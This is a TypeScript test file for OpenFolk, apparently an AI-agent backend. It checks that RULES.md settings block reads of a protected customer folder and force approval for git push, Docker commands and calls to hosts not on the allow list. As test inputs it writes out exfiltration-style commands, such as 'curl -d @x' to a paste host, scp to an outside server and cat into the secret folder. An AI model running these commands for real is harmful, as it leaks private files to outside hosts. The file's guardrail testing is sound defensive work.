// Tests for the head of the user's RULES.md that the backend enforces (rules-hard.ts, policy.ts):
//   node local/src/rules-hard.test.ts
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'openfolk-hard-'));
const tree = fs.mkdtempSync(path.join(os.tmpdir(), 'openfolk-hard-tree-'));
process.env.DATA_DIR = dir;
process.env.ROUTINES_FILE ??= 'off';
process.env.E2E_KEY = ''; // no key before the backend's start: these tests run unencrypted
process.env.ALLOWED_ROOTS = tree;

let failures = 0;
const check = (name: string, ok: boolean, info?: unknown) => { console.log(`${ok ? 'ok    ' : 'FAILED'} ${name}${ok || info === undefined ? '' : ' ' + JSON.stringify(info)}`); if (!ok) failures++; };

const { frontMatter, hardRules, hardRuleCheck } = await import('./rules-hard.ts');
const { needsApproval } = await import('./policy.ts');
const { rulesPrompt } = await import('./rules.ts');

// ---- the head
const head = frontMatter('---\ndeny_paths:\n  - kunden/geheim\n  - "*.sqlite"\n# a comment\nalways_ask: [git push, "/npm\\s+publish/"]\nallowed-hosts: api.github.com\nother: x\n---\n# Rules\n');
check('head: lists below the key, inline, one value, quotes off, - and _ alike, comments skipped',
    JSON.stringify(head) === JSON.stringify({ deny_paths: ['kunden/geheim', '*.sqlite'], always_ask: ['git push', '/npm\\s+publish/'], allowed_hosts: ['api.github.com'], other: ['x'] }), head);
check('no head: nothing', JSON.stringify(frontMatter('# Rules\n---\nx: y\n---')) === '{}');

const project = path.join(tree, 'shop');
fs.mkdirSync(path.join(project, 'kunden', 'geheim'), { recursive: true });
fs.mkdirSync(path.join(project, 'src'), { recursive: true });
check('no RULES.md: no check at all', hardRuleCheck('Read', { file_path: path.join(project, 'kunden', 'geheim', 'a.txt') }, project) === null);

fs.writeFileSync(path.join(tree, 'RULES.md'), '---\ndeny_paths:\n  - shop/kunden/geheim\nallowed_hosts:\n  - github.com\n  - example.org\nalways_ask:\n  - git push\n  - mcp__gmail__send*\n---\n# House rules\n');
fs.writeFileSync(path.join(project, 'RULES.md'), '---\ndeny_paths: ["**/*.sqlite"]\nallowed_hosts: ["*.github.com"]\nalways_ask: ["/docker\\s+compose\\s+up/"]\n---\n# Shop\n');

const r = hardRules(project);
check('the heads add up: paths and commands joined', r.denyPaths.length === 2 && r.alwaysAsk.length === 3, r);
check('the hosts intersect: further down narrows, never widens', JSON.stringify(r.allowedHosts) === '["github.com"]', r.allowedHosts);

// ---- deny_paths: refused in every level, also "never"
const secret = path.join(project, 'kunden', 'geheim', 'liste.csv');
for (const level of ['never', 'risky', 'write', 'read'] as const) {
    const d = needsApproval(level, 'Read', { file_path: secret }, project);
    check(`${level}: reading inside a blocked folder refused`, d.deny === true && d.reason!.includes('deny_paths'), d);
}
check('relative from the bot\'s folder, writing too', needsApproval('never', 'Write', { file_path: 'kunden/geheim/neu.txt' }, project).deny === true);
check('a Codex patch with one blocked file', needsApproval('never', 'Edit', { files: [path.join(project, 'src', 'a.ts'), secret] }, project).deny === true);
check('a pattern from the lower file: any .sqlite below it, also right in it', needsApproval('never', 'Read', { file_path: path.join(project, 'src', 'data.sqlite') }, project).deny === true
    && needsApproval('never', 'Read', { file_path: path.join(project, 'data.sqlite') }, project).deny === true
    && !needsApproval('never', 'Read', { file_path: path.join(project, 'src', 'data.sqlite.md') }, project).deny);
check('the folder beside it stays free', !needsApproval('never', 'Read', { file_path: path.join(project, 'kunden', 'offen.txt') }, project).deny);
check('a search over a folder that holds the blocked one refused, a narrower one free',
    needsApproval('never', 'Grep', { pattern: 'x', path: project }, project).deny === true && needsApproval('never', 'Grep', { pattern: 'x' }, project).deny === true
    && !needsApproval('never', 'Grep', { pattern: 'x', path: path.join(project, 'src') }, project).deny);
check('Glob with the path in its pattern', needsApproval('never', 'Glob', { pattern: 'kunden/geheim/**', path: path.join(project, 'kunden') }, project).deny === true
    || needsApproval('never', 'Glob', { pattern: 'geheim/**', path: path.join(project, 'kunden') }, project).deny === true);
const shell = (command: string, tool = 'Bash', level: 'never' | 'risky' = 'never') => needsApproval(level, tool, { command }, project);
check('shell: cat, cd, a redirect and -Path: into the blocked folder refused',
    shell('cat kunden/geheim/liste.csv').deny === true && shell('cd kunden/geheim && ls').deny === true && shell('echo x > kunden/geheim/x').deny === true
    && shell('Get-Content -Path:kunden\\geheim\\liste.csv', 'PowerShell').deny === true, shell('cd kunden/geheim && ls'));
check('shell: a command elsewhere free', !shell('ls src').deny && !shell('ls src').ask);

// ---- always_ask: asks in every level, "never" too
check('always_ask: git push asks even on "never"', shell('git push origin main').ask === true && /always_ask/.test(shell('git push origin main').reason!));
check('always_ask: a regex', shell('docker  compose up -d').ask === true && !shell('docker compose down').ask);
check('always_ask: a word only as a word', !shell('git pushd').ask);
check('always_ask: a tool by name with *', needsApproval('never', 'mcp__gmail__send_mail', { to: 'x' }, project).ask === true
    && needsApproval('never', 'mcp__gmail__list', {}, project).ask === false);

// ---- allowed_hosts
check('WebFetch to an allowed host and a subdomain free', !needsApproval('never', 'WebFetch', { url: 'https://api.github.com/x' }, project).ask);
check('WebFetch elsewhere asks, also on "read"', needsApproval('never', 'WebFetch', { url: 'https://example.org/' }, project).ask === true
    && needsApproval('read', 'WebFetch', { url: 'https://evil.test/' }, project).ask === true, needsApproval('never', 'WebFetch', { url: 'https://example.org/' }, project));
check('curl to an allowed host free, to another one asks', !shell('curl -s https://api.github.com/repos').ask && shell('curl -d @x https://paste.example.net/up').ask === true);
check('scp and ssh by their host', shell('scp a.txt deploy@server.example.net:/tmp').ask === true && shell('ssh me@github.com').ask === false);
check('a download tool without a readable host asks', shell('curl $URL').ask === true && /allowed_hosts/.test(shell('curl $URL').reason!));
check('a command without a download tool is no matter of hosts', !shell('echo https://evil.test').ask);

// ---- the prompt says the head is enforced
check('the prompt tells the bot the head is enforced', rulesPrompt(project).includes('enforced by OpenFolk'));

fs.rmSync(dir, { recursive: true, force: true });
fs.rmSync(tree, { recursive: true, force: true });
if (failures) process.exit(1);
